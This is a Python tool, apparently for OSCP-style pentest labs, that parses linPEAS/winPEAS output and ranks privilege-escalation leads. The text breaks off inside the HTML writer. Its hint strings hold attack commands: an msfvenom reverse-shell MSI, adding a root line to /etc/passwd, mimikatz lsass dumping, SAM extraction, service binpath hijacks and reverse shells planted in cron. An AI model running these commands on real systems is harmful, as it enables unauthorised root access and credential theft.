#!/usr/bin/env python3
"""peasread - read linPEAS / winPEAS output like a human, on the OSCP.

The official PEASS-ng parsers (parsers/peas2json.py + json2html.py) break on real
captures:
  * peas2json opens the file as strict UTF-8, so it crashes on
      - real linPEAS output (it dumps raw bytes from files and browser DBs),
      - PowerShell `>` captures (UTF-16 with a BOM),
      - cmd.exe `>` captures (CP437 box characters);
  * it only knows the box headers, so winPEAS.ps1 output (`====||` headers)
    comes back as an empty {} with every finding silently dropped;
  * repeated section titles overwrite each other;
  * json2html pulls jQuery and Bootstrap from CDNs, so the report breaks offline.

peasread fixes those and puts triage first:
  CHECK THESE FIRST  the usual ways up (sudo, SUID, groups, cron, keys, passwords,
                     token privileges, services) read out of the right sections,
                     each with the next command. Works without colours too.
  [95%]  red-on-yellow = PEAS's "95% a privesc vector"
  [RED]  red            = PEAS's "you should take a look" (counted per section)
  Kernel / CVE version matches are listed last: they are the last resort.

Usage:
  peasread wp.txt              triage on screen + wp.clean.txt / wp.json / wp.html
  peasread wp.txt -o ~/loot    write the reports somewhere else
  peasread wp.txt --top 60     also print 60 [RED] lines on screen
"""
import argparse
import html
import json
import os
import re
import sys

__version__ = "2.0"

CSI = re.compile(r'\x1b\[[0-9;?]*[ -/]*[@-~]')          # every ANSI control sequence
SGR = re.compile(r'\x1b\[([0-9;]*)m')                    # colour / style sequences
BARE_SGR = re.compile(r'\[(\d{1,3}(?:;\d{1,3})*)m')      # colour codes whose ESC byte was lost

# Box headers (linPEAS, macPEAS, winPEAS.exe), checked in upstream's order.
BOX_MAIN, BOX_SUB, BOX_SUB3, BOX_INFO = '══════════════╣', '╔══════════╣', '══╣', '╚ '
# winPEAS.ps1 headers:  ====||SYSTEM INFORMATION ||====   and   =========|| WINDOWS HOTFIXES
PS1_MAIN = re.compile(r'^\s*={10,}\|\|\s*(.+?)\s*\|\|\s*={3,}\s*$')
PS1_SUB = re.compile(r'^\s*={5,}\|\|\s*(.+?)\s*$')
BOX_CHARS = '═╔╗╚╝╠╣║'

FG = {30: 'dark', 31: 'red', 32: 'green', 33: 'yellow', 34: 'blue', 35: 'magenta',
      36: 'cyan', 37: 'grey', 90: 'dark', 91: 'red', 92: 'green', 93: 'yellow',
      94: 'blue', 95: 'magenta', 96: 'cyan', 97: 'white'}
# Colour names from the upstream JSON schema, so the official json2html still renders our JSON.
UPSTREAM = {'crit': 'REDYELLOW', 'red': 'RED', 'green': 'GREEN', 'yellow': 'YELLOW',
            'blue': 'BLUE', 'magenta': 'MAGENTA', 'cyan': 'CYAN', 'grey': 'LIGHT_GREY',
            'white': 'LIGHT_GREY', 'dark': 'DARKGREY'}
TAG = {'95%': '[95%]', 'red': '[RED]'}
PRE = 'Preamble (banner & legend)'
NO_HEADERS = 'Output (no section headers found)'


# --------------------------------------------------------------------- decoding
def read_text(path):
    """Decode any PEAS capture. Returns (text, how it was decoded)."""
    with open(path, 'rb') as f:
        data = f.read()
    if data[:2] in (b'\xff\xfe', b'\xfe\xff'):
        return data.decode('utf-16', 'replace'), 'UTF-16 with BOM (PowerShell `>` capture)'
    if data[:3] == b'\xef\xbb\xbf':
        return data[3:].decode('utf-8', 'replace'), 'UTF-8 with BOM'
    head = data[:4096]
    if head and head.count(b'\x00') > len(head) // 4:
        return data.decode('utf-16-le', 'replace'), 'UTF-16-LE, no BOM'
    try:
        return data.decode('utf-8'), 'UTF-8'
    except UnicodeDecodeError:
        pass
    # Not clean UTF-8. Real linPEAS output is UTF-8 with stray bytes from files it dumped;
    # a cmd.exe `>` capture is the OEM codepage. The box characters tell the two apart,
    # and guessing wrong would mangle every header, so never fall back blindly.
    if data.count(b'\xcd\xcd\xcd') > data.count(b'\xe2\x95\x90'):
        return data.decode('cp437', 'replace'), 'CP437 (cmd.exe `>` capture)'
    text = data.decode('utf-8', 'replace')
    return text, 'UTF-8 (%d invalid bytes replaced)' % text.count('�')


def restore_lost_escapes(text):
    """Some copy/paste paths drop the ESC byte and leave '[1;31m' in the text."""
    if '\x1b' in text or len(BARE_SGR.findall(text)) < 20:
        return text, False
    return BARE_SGR.sub(lambda m: '\x1b[' + m.group(1) + 'm', text), True


def strip_ansi(s):
    return CSI.sub('', s).replace('\x1b', '').replace('\r', '')


# --------------------------------------------------------------------- colours
def sgr_class(params, current):
    """Colour class after an SGR sequence, given the class before it."""
    nums = [int(x) for x in params.split(';') if x.isdigit()] or [0]
    fg = bg = None
    reset = False
    for n in nums:
        if n == 0:
            fg = bg = None
            reset = True
        elif n in FG:
            fg = n
        elif 40 <= n <= 47 or 100 <= n <= 107:
            bg = n
    if fg is None and bg is None:
        return None if reset else current          # bold/italic alone keeps the colour
    if fg in (31, 91) and bg in (43, 103):
        return 'crit'                               # PEAS RED/YELLOW = 95% privesc vector
    return FG.get(fg, current)


def segments(raw):
    """Split a raw line into (colour class, plain text) runs."""
    out, cls, pos = [], None, 0
    for m in SGR.finditer(raw):
        if m.start() > pos:
            out.append((cls, strip_ansi(raw[pos:m.start()])))
        cls = sgr_class(m.group(1), cls)
        pos = m.end()
    out.append((cls, strip_ansi(raw[pos:])))
    return [(c, t) for c, t in out if t]


def severity(segs):
    classes = {c for c, t in segs if t.strip()}
    if 'crit' in classes:
        return '95%'
    if 'red' in classes:
        return 'red'
    return None


def colors_of(segs):
    """Upstream-style {COLOUR: [coloured strings]} (first colour wins, like upstream)."""
    out, seen = {}, set()
    for cls, text in segs:
        text = text.strip()
        if not cls or not text or text in seen:
            continue
        seen.add(text)
        out.setdefault(UPSTREAM[cls], []).append(text)
    return out


ATTACK_IDS = re.compile(r'\s*\(T\d{4}(?:\.\d{3})?(?:\s*,\s*T\d{4}(?:\.\d{3})?)*\)')


def clean_title(s):
    s = strip_ansi(s)
    for c in BOX_CHARS:
        s = s.replace(c, '')
    s = ATTACK_IDS.sub('', s)        # winPEAS stuffs MITRE ATT&CK id blobs in titles - noise in the path
    return s.strip() or '(untitled)'


# --------------------------------------------------------------------- parsing
class Tree:
    """Upstream JSON shape: {title: {sections, lines, infos}}, at most 3 levels."""

    def __init__(self):
        self.root = {}
        self.nodes = [None, None, None]
        self.names = [None, None, None]
        self.cur = None
        self.flat = []                       # (section path, line entry) for triage

    @staticmethod
    def _unique(parent, title):
        # Upstream overwrites a repeated title and loses the earlier section.
        if title not in parent:
            return title
        i = 2
        while '%s (%d)' % (title, i) in parent:
            i += 1
        return '%s (%d)' % (title, i)

    def open(self, level, title):
        if level == 1:
            parent = self.root
        elif level == 2:
            if self.nodes[0] is None:
                self.open(1, PRE)
            parent = self.nodes[0]['sections']
        else:
            base = self.nodes[1] or self.nodes[0]
            if base is None:
                self.open(1, PRE)
                base = self.nodes[0]
            parent = base['sections']
        title = self._unique(parent, title)
        node = {'sections': {}, 'lines': [], 'infos': []}
        parent[title] = node
        i = level - 1
        self.nodes[i], self.names[i] = node, title
        for j in range(i + 1, 3):
            self.nodes[j] = self.names[j] = None
        self.cur = node

    def path(self):
        return tuple(n for n in self.names if n)

    def info(self, text):
        if self.cur is None:
            self.open(1, PRE)
        self.cur['infos'].append(text)

    def line(self, entry):
        if self.cur is None:
            self.open(1, PRE)
        self.cur['lines'].append(entry)
        self.flat.append((self.path(), entry))


def parse(text):
    tree = Tree()
    stats = {'box': 0, 'ps1': 0, 'lines': 0, 'colored': 0}
    for raw in text.split('\n'):
        raw = raw.rstrip('\r')
        clean = strip_ansi(raw)
        stripped = clean.strip()
        if not stripped:
            continue
        if BOX_MAIN in clean:
            tree.open(1, clean_title(clean))
            stats['box'] += 1
        elif BOX_SUB in clean:
            tree.open(2, clean_title(clean))
            stats['box'] += 1
        elif BOX_SUB3 in clean:
            tree.open(3, clean_title(clean))
            stats['box'] += 1
        elif stripped.startswith(BOX_INFO):
            tree.info(clean_title(clean))
        else:
            m = PS1_MAIN.match(clean)
            if m:
                tree.open(1, m.group(1))
                stats['ps1'] += 1
                continue
            m = PS1_SUB.match(clean)
            if m:
                tree.open(2, m.group(1))
                stats['ps1'] += 1
                continue
            segs = segments(raw)
            sev = severity(segs)
            stats['lines'] += 1
            if any(c for c, _ in segs):
                stats['colored'] += 1
            tree.line({'raw_text': raw, 'clean_text': clean.rstrip(),
                       'colors': colors_of(segs), 'severity': sev})
    if not (stats['box'] or stats['ps1']) and PRE in tree.root:
        # No headers at all: it's not a preamble, it's the whole output.
        tree.root = {NO_HEADERS: tree.root.pop(PRE)}
        tree.flat = [((NO_HEADERS,) + p[1:], e) for p, e in tree.flat]
    return tree, stats


def triage(tree, stats):
    has_headers = bool(stats['box'] or stats['ps1'])
    crit, red, seen = [], [], set()
    for path, e in tree.flat:
        if has_headers and path and path[0] == PRE:
            continue                         # the colour legend lives here: not findings
        sev = e['severity']
        if not sev:
            continue
        key = (sev, e['clean_text'].strip())
        if key in seen:
            continue
        seen.add(key)
        (crit if sev == '95%' else red).append((path, e))
    return crit, red


def detect_tool(text):
    head = strip_ansi(text[:60000]).lower()
    for name, label in (('winpeas', 'winPEAS'), ('macpeas', 'macPEAS'), ('linpeas', 'linPEAS')):
        if name in head:
            return label
    return 'PEAS'


def describe_format(stats):
    if stats['box'] and stats['ps1']:
        return 'mixed box + ====|| headers'
    if stats['box']:
        return 'box headers (linPEAS / winPEAS.exe / macPEAS)'
    if stats['ps1']:
        return 'winPEAS.ps1 (====|| headers)'
    return 'no section headers found - kept as one block'


def warnings_for(stats, restored):
    w = []
    if restored:
        w.append("Colour codes had lost their ESC byte (copy/paste?) - restored them.")
    if stats['lines'] and not stats['colored']:
        w.append("No colour codes in this capture, so severity triage is OFF. winPEAS.exe: "
                 "don't pass `notcolor`. winPEAS.ps1 never writes colours to a file - read "
                 "the clean text and search it.")
    if stats['lines'] < 40 and not stats['box']:
        w.append("Capture looks almost empty. winPEAS.ps1 prints with Write-Host, which `>` "
                 "does not capture - re-run it as:  .\\winPEAS.ps1 *> wp.txt")
    return w


# --------------------------------------------------------------------- leads
# PEAS colours every line that contains a red word, so the raw [RED] list is
# hundreds of lines long and the one that matters is buried. The rules below
# read the sections that usually hold the way up and say what to do next.
# They work on the text, so they also fire on captures with no colours.
ROOT_GROUPS = {
    'docker': "docker images; docker run -v /:/mnt --rm -it <image> chroot /mnt sh",
    'lxd': "lxd/lxc group: import a small image, start it with security.privileged=true, mount / inside",
    'lxc': "lxd/lxc group: import a small image, start it with security.privileged=true, mount / inside",
    'disk': "df -h; debugfs <root device>   then: cat /etc/shadow, cat /root/.ssh/id_rsa",
    'shadow': "cat /etc/shadow, then crack: hashcat -m 1800 (sha512crypt) or john",
    'adm': "grep -rniE 'pass|pwd' /var/log 2>/dev/null   (adm can read the logs)",
    'sudo': "sudo -l   (needs this user's password; if you have it: sudo su)",
    'wheel': "sudo -l   (needs this user's password; if you have it: sudo su)",
    'admin': "sudo -l   (needs this user's password; if you have it: sudo su)",
    'root': "find / -group root -perm -g=w -type f 2>/dev/null | grep -v proc",
}
GTFO_SUID = set('''aa-exec ab agetty alpine ar arj arp as ascii-xfr ash aspell atobm awk base32
base64 basenc basez bash bc bridge busybox bzip2 cabal capsh cat chmod choom chown chroot clamscan
cmp column comm cp cpio cpulimit csh csplit csvtool cupsfilter curl cut dash date dd debugfs dialog
diff dig distcc dmsetup docker dosbox ed efax elvish emacs env eqn espeak expand expect file find
fish flock fmt fold gawk gcore gdb genie genisoimage gimp grep gtester gzip hd head hexdump highlight
hping3 iconv install ionice ip ispell jjs join jq jrunscript julia ksh ksshell kubectl ld.so less
logsave look lua make mawk minicom more mosquitto msgattrib msgcat msgconv msgfilter msgmerge msguniq
multitime mv nasm nawk ncftp nft nice nl nm nmap node nohup od openssl openvpn pandoc paste perf perl
pexec pg php pidstat pr ptx python python2 python3 rc readelf restic rev rlwrap rsync rtorrent
run-parts rview rvim sash scanmem sed setarch setfacl setlksm shuf soelim softlimit sort sqlite3 ss
ssh-agent ssh-keygen ssh-keyscan sshpass start-stop-daemon stdbuf strace strings sysctl systemctl tac
tail taskset tbl tclsh tee terraform tftp tic time timeout troff ul unexpand uniq unshare unsquashfs
unzip update-alternatives uudecode uuencode vagrant varnishncsa view vigr vim vimdiff vipw w3m watch
wc wget whiptail xargs xdotool xmodmap xmore xxd xz yash zsh zsoelim'''.split())
STD_BIN = ('/usr/bin/', '/bin/', '/usr/sbin/', '/sbin/', '/usr/lib/', '/usr/lib64/', '/lib/',
           '/lib64/', '/usr/libexec/', '/snap/', '/usr/lib32/')
BAD_CAPS = re.compile(r'cap_(setuid|setgid|dac_override|dac_read_search|sys_admin|sys_ptrace|'
                      r'sys_module|chown|fowner)', re.I)
SCRATCH = ('/tmp', '/var/tmp', '/run/', '/dev/', '/proc/', '/sys/', '/var/lib/php', '/var/crash',
           '/var/lock', '/snap/')
WIN_PRIVS = {
    'SeImpersonatePrivilege': "potato: GodPotato / PrintSpoofer / JuicyPotatoNG, run a reverse shell as SYSTEM",
    'SeAssignPrimaryTokenPrivilege': "potato: GodPotato / JuicyPotatoNG, run a reverse shell as SYSTEM",
    'SeBackupPrivilege': "reg save hklm\\sam sam & reg save hklm\\system system, then impacket-secretsdump -sam sam -system system LOCAL",
    'SeRestorePrivilege': "write any file: replace a service binary or utilman.exe",
    'SeDebugPrivilege': "dump lsass (mimikatz sekurlsa::logonpasswords) or migrate into a SYSTEM process",
    'SeTakeOwnershipPrivilege': "takeown /f <file> then icacls: take a service binary or the SAM",
    'SeLoadDriverPrivilege': "load a vulnerable driver (Capcom.sys route)",
    'SeManageVolumePrivilege': "SeManageVolumeExploit gives write on C:\\, then DLL hijack",
}
QUESTION = re.compile(r'═╣\s*(.+?)\?\s*\.{3,}\s*(.*)$')
ASK = {
    'writable passwd file': "openssl passwd -1 pass123, add a uid 0 line to /etc/passwd, su to it",
    'hashes inside passwd file': "copy the hash from /etc/passwd and crack it",
    'can i read shadow files': "copy /etc/shadow, crack: hashcat -m 1800 or john",
    'can i read opasswd file': "old password hashes: cat /etc/security/opasswd, crack them",
    'credentials in fstab/mtab': "read the credentials out of /etc/fstab",
    'can i read root folder': "ls -la /root; look for proof.txt, .ssh/id_rsa, history",
    'can i write in network-scripts': "writable ifcfg script runs as root: add a command to NAME=",
    'services with writable paths': "edit the file the root service runs, wait or restart it",
}
NEGATIVE = re.compile(r"^(no\b|not found|you don'?t have|you do not have|$)", re.I)
CRON_LINE = re.compile(r'^(?:\S+:\d+:)?\s*(?:@\w+|(?:[\d*/,\-]+\s+){4}[\w*/,\-]+)\s+(\S+)\s+(.+)$')
CVE_ID = re.compile(r'CVE-\d{4}-\d{3,7}')
UID_LINE = re.compile(r'uid=\d+\(([^)]+)\)\s+gid=\S+\s+groups=(\S+)')
SUID_LINE = re.compile(r'^-[rwx-]{2}([sSx-])[rwxsStT-]{6}\S*\s+\d+\s+(\S+)\s+\S+\s.*?(/\S+)')
HIST_CRED = re.compile(r'\s-p\s+\S|\s--pass|sshpass|passw\w*\s*[=:]|://[^/\s:]+:[^@\s]+@|'
                       r'\bmysql\b.*-p|\bcurl\b.*\s-u\s|\bsu\s+-?\s*\w', re.I)
PASS_WORD = re.compile(r'(pass(word|wd)?|pwd|secret|token)\w*["\']?\s*(=>|[=:])\s*\S', re.I)


def _in(path, *words):
    p = ' > '.join(path).lower()
    return any(w in p for w in words)


def _groups(text):
    m = UID_LINE.search(text)
    if not m:
        return None, []
    return m.group(1), re.findall(r'\(([^)]+)\)', m.group(2))


def find_leads(tree):
    """Read the sections that usually hold the way up. Returns (leads, cve, notes).
    A lead is {'rank', 'what', 'evidence': [str], 'next': str}."""
    leads, order = {}, []

    def add(rank, what, evidence, nxt):
        evidence = evidence.strip()
        if what not in leads:
            leads[what] = {'rank': rank, 'what': what, 'evidence': [], 'next': nxt}
            order.append(what)
        if evidence and evidence not in leads[what]['evidence']:
            leads[what]['evidence'].append(evidence)

    me, cve, notes, others = None, [], [], []
    shell_users = []
    for path, e in tree.flat:
        t = e['clean_text'].strip()
        low = t.lower()
        crit = e['severity'] == '95%'
        if not t or 'linpeas' in low or 'sed -e s,' in low:
            continue                                   # PEAS reporting on itself
        if path == (PRE,):
            continue                                   # banner and colour legend

        # ---- who am I, and who else is worth becoming
        if _in(path, 'basic information', 'my user') and 'uid=' in t and me is None:
            me, groups = _groups(t)
            for g in groups:
                if g in ROOT_GROUPS and g != me:
                    add(15, 'You are in the %s group' % g, t, ROOT_GROUPS[g])
        elif _in(path, 'all users & groups') and 'uid=' in t:
            name, groups = _groups(t)
            hot = [g for g in groups if g in ROOT_GROUPS and g != name]
            if name and name != 'root' and hot:
                others.append('%s (%s)' % (name, ', '.join(hot)))
        elif _in(path, 'users with console') and ':' in t:
            shell_users.append(t.split(':')[0])

        # ---- one-line checks:  ═╣ Writable passwd file? ..... No
        m = QUESTION.search(t)
        if m:
            q, ans = m.group(1).strip().lower(), m.group(2).strip()
            if q in ASK and not NEGATIVE.match(ans):
                add(20, 'PEAS check: %s' % m.group(1).strip(), ans, ASK[q])
            elif q.startswith('interesting runtime sockets') and 'you have write' in ans.lower():
                add(20, 'Writable container socket', ans,
                    "docker -H unix://<socket> run -v /:/mnt --rm -it <image> chroot /mnt sh")
            continue

        # ---- sudo
        if _in(path, "sudo -l", 'sudoers'):
            if 'NOPASSWD' in t or re.match(r'\((\w|[:, ])+\)\s+\S', t) or crit:
                add(10, 'sudo rule', t, "sudo -l, then look the binary up on GTFOBins (sudo section)")
        elif _in(path, 'suid', 'sgid') and not _in(path, 'igel'):
            m = SUID_LINE.match(t)
            if m:
                suid, owner, binpath = m.group(1) in 'sS', m.group(2), m.group(3)
                name = os.path.basename(binpath)
                odd = not binpath.startswith(STD_BIN)
                gtfo = suid and (name in GTFO_SUID or re.sub(r'[\d.]+$', '', name) in GTFO_SUID)
                if crit or odd or gtfo:
                    why = 'GTFOBins' if gtfo else 'not a system path' if odd else 'flagged by PEAS'
                    add(25, 'SUID/SGID binary worth a look', '%s  (owner %s, %s)' % (binpath, owner, why),
                        "GTFOBins SUID entry for the binary; if it is custom: strings / ltrace it, look for a relative command to hijack via PATH")
        elif _in(path, 'capabilities') and not _in(path, 'processes with', 'shell cap', 'parent proc'):
            if t.startswith('/') and BAD_CAPS.search(t):
                add(30, 'File capability', t, "GTFOBins capabilities entry, e.g. python: os.setuid(0); os.system('/bin/sh')")
        elif _in(path, 'writable files', 'group writable', 'writable root-owned', 'writable log files',
                 'permissions in init', 'writable systemd', 'writable environmentfile'):
            if t.startswith('/') and not t.startswith(SCRATCH) and not (me and t.startswith('/home/%s' % me)):
                add(35, 'Writable file outside your home', t,
                    "if root runs or reads it (cron, service, PATH, passwd, authorized_keys): put your command in it")
        elif _in(path, 'cron'):
            m = CRON_LINE.match(t)
            if m and not re.search(r'run-parts|anacron', t):
                add(40, 'Cron job', t, "ls -la the script and its folder; writable = add a reverse shell; watch it with pspy")
            elif crit:
                add(40, 'Cron job', t, "ls -la the script and its folder; writable = add a reverse shell; watch it with pspy")
        elif _in(path, 'private ssh keys', 'ssh identity'):
            if t.startswith('/'):
                add(45, 'SSH private key you can read', t, "")
        elif _in(path, 'passwords in history', 'history cmd'):
            if HIST_CRED.search(t) and not re.search(r'\b(grep|find)\b', t):
                add(50, 'Password-like line in a history file', t, "try it with su for every user, and with sudo -l")
        elif _in(path, 'passwords in php', 'possible password', 'analyzing env files', 'htpasswd',
                 'credential configuration', 'passwords inside logs', 'passwords inside pam',
                 'tty (sudo/su) passwords', 'database settings'):
            if PASS_WORD.search(t) or crit:
                add(50, 'Password in a config or log', t, "try it with su for every user, sudo -l, ssh and the database")
        elif _in(path, 'nfs') and 'no_root_squash' in low:
            add(55, 'NFS export with no_root_squash', t,
                "mount it from Kali as root, drop a SUID bash copy, run it on the box with -p")
        elif _in(path, 'active ports', 'listening ports'):
            m = re.search(r'(127\.0\.0\.\d+|\[?::1\]?):(\d+)', t)
            if m and not re.search(r':(53|631|323|25)\b', m.group(0)):
                add(60, 'Service listening on localhost only', t,
                    "forward it and look: ssh -L %s:127.0.0.1:%s user@box  (or chisel / ligolo)" % (m.group(2), m.group(2)))
        elif _in(path, 'added by user', 'unexpected in /opt', 'readable files belonging to root',
                 'mails (limit'):
            if not re.match(r'(total \d+|d\S+\s+\d+\s+\S+\s+\S+\s+\d+\s.*\s\.\.?$)', t) and 'Not Found' not in t:
                add(65, 'File someone put there', t, "read it; check who runs it and whether you can write it")
        elif _in(path, 'files inside others home'):
            if not re.search(r'/\.(bash_logout|profile|bashrc|zshrc|cache)\b', t) and not t.startswith('/var/www'):
                add(66, "Readable file in another user's home", t, "read it")

        # ---- Windows (winPEAS.exe / .ps1 / .bat): matched on the marker text
        for priv, nxt in WIN_PRIVS.items():
            if priv in t and re.search(r'enabled', t, re.I):
                add(10, 'Token privilege %s' % priv, t, nxt)
        if re.search(r'AlwaysInstallElevated set to 1', t, re.I):
            add(12, 'AlwaysInstallElevated is on', t,
                "msfvenom -p windows/x64/shell_reverse_tcp LHOST=<kali> LPORT=<port> -f msi -o s.msi; msiexec /quiet /qn /i s.msi")
        if re.search(r'Default(Password|UserName|DomainName)\s*:\s*\S', t):
            add(14, 'AutoLogon credentials', t, "use them: runas, evil-winrm, nxc, RDP")
        if 'No quotes and Space detected' in t:
            add(20, 'Unquoted service path', t, "icacls each folder in the path; writable = drop <firstword>.exe there, restart the service")
        if 'YOU CAN MODIFY THIS SERVICE' in t:
            add(20, 'Service you can modify', t, 'sc config <svc> binpath= "C:\\path\\shell.exe" & sc stop <svc> & sc start <svc>')
        if re.search(r'(File|Folder) Permissions.*(AllAccess|FullControl|WriteData|GenericAll|GenericWrite|Modify|Write\b)', t):
            add(25, 'Writable service / autorun / task file', t, "replace the binary (keep a copy), then restart the service or wait for the task")
        if 'Possible DLL Hijacking' in t:
            add(26, 'DLL hijack folder', t, "msfvenom -f dll, name it after a DLL the program fails to load (procmon), restart it")
        if re.search(r'PS history file:\s*\S', t):
            add(30, 'PowerShell history file', t, "type that file; look for passwords and -Credential lines")
        if _in(path, 'unattend', 'cached gpp', 'putty sessions', 'credential manager', 'windows vault',
               'known files that can contain creds', 'sam, security and system') and (crit or e['severity'] == 'red'):
            add(35, 'Stored credentials (%s)' % path[-1], t, "read the file or entry; try the password everywhere")

        # ---- kernel and CVE checks: one bucket, shown last
        if crit and (_in(path, 'cve-', 'kernel exploit', 'exploit suggester', 'kernel modules', 'sudo version')
                     or CVE_ID.search(t)):
            ids = CVE_ID.findall(t) or CVE_ID.findall(' '.join(path))
            name = re.search(r'Name:\s*([^|]+)', t)
            tested = low.startswith('vulnerable')
            for i in ids[:2]:
                if not any(c['id'] == i for c in cve):
                    cve.append({'id': i, 'name': name.group(1).strip() if name else '', 'tested': tested})
            e['_cve'] = True

    if 'SSH private key you can read' in leads:
        who = [u for u in shell_users if u != me] or ['<user>']
        leads['SSH private key you can read']['next'] = (
            "copy it to Kali, chmod 600, then try each user with a shell: ssh -i id_rsa %s@<ip>" % '|'.join(who))
    if others:
        add(70, 'Other users who can reach root', ', '.join(others),
            "become one of them first (password reuse, keys, their files), then use the group")
    a, b = leads.get('File someone put there'), leads.get("Readable file in another user's home")
    if a and b:
        b['evidence'] = [x for x in b['evidence'] if not any(x in y for y in a['evidence'])]
        if not b['evidence']:
            order.remove(b['what'])
    for path, e in tree.flat:
        if _in(path, "sudo -l") and 'no cached sudo token' in e['clean_text'].lower():
            notes.append("PEAS could not run sudo -l (it needs the password). Run it by hand once you have one.")
            break
    out = sorted((leads[w] for w in order), key=lambda l: l['rank'])
    return out, cve, notes


def lead_lines(leads, cve, notes, width=150, cap=6):
    """The 'check these first' block as plain lines, shared by the screen and the text report."""
    out = []
    for n, l in enumerate(leads, 1):
        out.append(('head', '%2d. %s' % (n, l['what'])))
        for ev in l['evidence'][:cap]:
            out.append(('ev', ev if len(ev) <= width else ev[:width - 3] + '...'))
        if len(l['evidence']) > cap:
            out.append(('more', '+%d more' % (len(l['evidence']) - cap)))
        if l['next']:
            out.append(('next', l['next']))
    if not leads:
        out.append(('ev', 'nothing matched the usual ways up - read the 95% and [RED] lines below'))
    for n in notes:
        out.append(('note', n))
    tested, rest = cve_line(cve)
    if tested or rest:
        out.append(('khead', 'Kernel / CVE checks (last resort: try everything above first)'))
        if tested:
            out.append(('ktest', 'PEAS tested and says vulnerable: ' + ', '.join(tested)))
        if rest:
            out.append(('kver', 'version match only, not tested: ' + ', '.join(rest)))
    return out


def leftovers(crit, red):
    """What the rules did not turn into a lead: the other 95% lines, and [RED] counted per section."""
    other = [(p, e) for p, e in crit if not e.get('_cve')
             and 'linpeas' not in e['clean_text'].lower() and 'sed -E s,' not in e['clean_text']]
    counts = {}
    for p, e in red:
        k = fmt_path(p[:2])
        counts[k] = counts.get(k, 0) + 1
    return other, sorted(counts.items(), key=lambda kv: -kv[1])


def cve_line(cve):
    tested = [c for c in cve if c['tested']]
    rest = [c for c in cve if not c['tested']]
    fmt = lambda c: c['id'] + (' (%s)' % c['name'] if c['name'] else '')
    return [fmt(c) for c in tested], [fmt(c) for c in rest]


# --------------------------------------------------------------------- outputs
def count_sections(node_map):
    n = 0
    for node in node_map.values():
        n += 1 + count_sections(node['sections'])
    return n


def fmt_path(path):
    return ' > '.join(path)


def write_text(dest, meta, tree, crit, red):
    out = []
    o = out.append
    o('peasread %s - %s' % (__version__, meta['input']))
    o('Tool: %s   Format: %s   Encoding: %s' % (meta['tool'], meta['format'], meta['encoding']))
    o('Sections: %d   Lines: %d   Coloured: %d' % (meta['sections'], meta['lines'], meta['colored']))
    o("Tags:  [95%] red-on-yellow = 95% privesc vector    [RED] = take a look")
    o("Quick: grep -F '[95%%]' %s      grep -F '[RED]' %s" % (meta['name'], meta['name']))
    for w in meta['warnings']:
        o('!! ' + w)
    o('')
    o('=' * 28 + ' CHECK THESE FIRST ' + '=' * 27)
    pad = {'head': '', 'ev': '      ', 'more': '      ', 'next': '    next: ', 'note': '  note: ',
           'khead': '\n', 'ktest': '      ', 'kver': '      '}
    for kind, text in lead_lines(meta.get('leads', []), meta.get('cve', []), meta.get('notes', []), width=400, cap=40):
        o(pad[kind] + text)
    o('')
    o('=' * 30 + ' TOP FINDINGS ' + '=' * 30)
    if not crit and not red:
        o('(none tagged)' if meta['colored'] else '(no colour codes - severity unknown)')
    for path, e in crit + red:
        o('%s %s :: %s' % (TAG[e['severity']], fmt_path(path), e['clean_text'].strip()))
    o('')
    o('=' * 30 + ' FULL OUTPUT ' + '=' * 31)

    def walk(node_map, depth):
        for title, node in node_map.items():
            mark = {0: '\n######## %s ########', 1: '\n==== %s ====', 2: '\n-- %s --'}[min(depth, 2)]
            o(mark % title)
            for e in node['lines']:
                o('%-6s%s' % (TAG.get(e['severity'], ''), e['clean_text']))
            for i in node['infos']:
                o('      -> ' + i)
            walk(node['sections'], depth + 1)

    walk(tree.root, 0)
    with open(dest, 'w', encoding='utf-8') as f:
        f.write('\n'.join(out) + '\n')


def _line_html(e):
    parts = []
    for cls, text in segments(e['raw_text']):
        t = html.escape(text)
        parts.append('<span class="%s">%s</span>' % (cls, t) if cls else t)
    sev = e['severity']
    badge = ('<b class="tag t95">95%</b>' if sev == '95%' else
             '<b class="tag tred">RED</b>' if sev == 'red' else '')
    return '<div class="ln%s">%s%s</div>' % (' hit' if sev else '', badge, ''.join(parts))


def _subtree_hits(node):
    c = sum(1 for e in node['lines'] if e['severity'] == '95%')
    r = sum(1 for e in node['lines'] if e['severity'] == 'red')
    for child in node['sections'].values():
        cc, rr = _subtree_hits(child)
        c, r = c + cc, r + rr
    return c, r


def write_html(dest, meta, tree, crit, red):
    ids = {}
    counter = [0]
    body = []

    def walk(node_map, prefix):
        for title, node in node_map.items():
            counter[0] += 1
            sid = 's%d' % counter[0]
            ids[prefix + (title,)] = sid
            c, r = _subtree_hits(node)
            badges = (('<b class="tag t95">%d&times;95%%</b>' % c if c else '') +
                      ('<b class="tag tred">%d&times;RED</b>' % r if r else ''))
            body.append('<details id="%s"%s><summary>%s%s</summary><div class="bd">'
                        % (sid, ' open' if (c or r) else '', html.escape(title), badges))
            body.extend(_line_html(e) for e in node['lines'])
            if node['infos']:
                links = []
                for i in node['infos']:
                    if re.match(r'https?://', i):
                        links.append('<a href="%s" target="_blank" rel="noopener noreferrer">%s</a>'
                                     % (html.escape(i, quote=True), html.escape(i)))
                    else:
                        links.append(html.escape(i))
                body.append('<div class="infos">' + '<br>'.join(links) + '</div>')
            walk(node['sections'], prefix + (title,))
            body.append('</div></details>')

    walk(tree.root, ())
    top = []
    for path, e in crit + red:
        sid = ids.get(path, '')
        top.append('<li><b class="tag %s">%s</b> <a class="path" href="#%s">%s</a><br>'
                   '<span class="find">%s</span></li>'
                   % ('t95' if e['severity'] == '95%' else 'tred',
                      '95%' if e['severity'] == '95%' else 'RED',
                      sid, html.escape(fmt_path(path)), html.escape(e['clean_text'].strip())))
    if not top:
        top.append('<li>%s</li>' % ('Nothing tagged red or red-on-yellow.' if meta['colored']
                                    else 'No colour codes in this capture - severity unknown.'))
    first = []
    for l in meta.get('leads', []):
        ev = ''.join('<div class="find">%s</div>' % html.escape(x) for x in l['evidence'][:40])
        nxt = '<div class="nxt">next: %s</div>' % html.escape(l['next']) if l['next'] else ''
        first.append('<li><b>%s</b>%s%s</li>' % (html.escape(l['what']), ev, nxt))
    if not first:
        first.append('<li>Nothing matched the usual ways up. Read the 95% and RED lines below.</li>')
    tested, rest = cve_line(meta.get('cve', []))
    kern = ''
    if tested or rest:
        kern = '<p class="kern"><b>Kernel / CVE checks, last resort.</b> %s%s</p>' % (
            'Tested vulnerable: %s. ' % html.escape(', '.join(tested)) if tested else '',
            'Version match only: %s.' % html.escape(', '.join(rest)) if rest else '')
    kern += ''.join('<p class="kern">%s</p>' % html.escape(n) for n in meta.get('notes', []))
